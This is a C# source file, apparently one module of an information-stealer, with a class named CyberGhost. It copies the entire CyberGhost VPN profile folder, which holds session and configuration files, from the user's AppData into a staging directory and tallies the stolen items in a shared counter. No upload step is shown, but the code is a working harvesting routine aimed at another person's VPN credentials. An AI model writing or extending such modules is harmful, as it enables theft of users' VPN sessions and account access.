using System;
using System.IO;

namespace SHARP
{
    class CyberGhost
    {
        public static void SaveFileSession(string head)
        {
            string sourceDirectory = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "\\CyberGhost"; ;

            string targetDirectory = head + "\\VPN\\CyberGhost";

            if (!Directory.Exists(sourceDirectory))
            {
                Console.WriteLine("Исходная директория не существует.");
                return;
            }

            if (!Directory.Exists(targetDirectory))
            {
                Directory.CreateDirectory(targetDirectory);
            }

            string[] files = Directory.GetFiles(sourceDirectory);

            foreach (string file in files)
            {
                string fileName = Path.GetFileName(file);
                string destFile = Path.Combine(targetDirectory, fileName);
                File.Copy(file, destFile, true);
                Console.WriteLine($"Файл {fileName} скопирован успешно.");
                Counting.cgv++;

            }

            string[] subDirectories = Directory.GetDirectories(sourceDirectory);

            foreach (string subDirectory in subDirectories)
            {
                string subDirectoryName = Path.GetFileName(subDirectory);
                string targetSubDirectory = Path.Combine(targetDirectory, subDirectoryName);
                Directory.CreateDirectory(targetSubDirectory);
                Filemanager.CopyDirectory(subDirectory, targetSubDirectory);
                Counting.cgv++;
            }

        }
    }
}


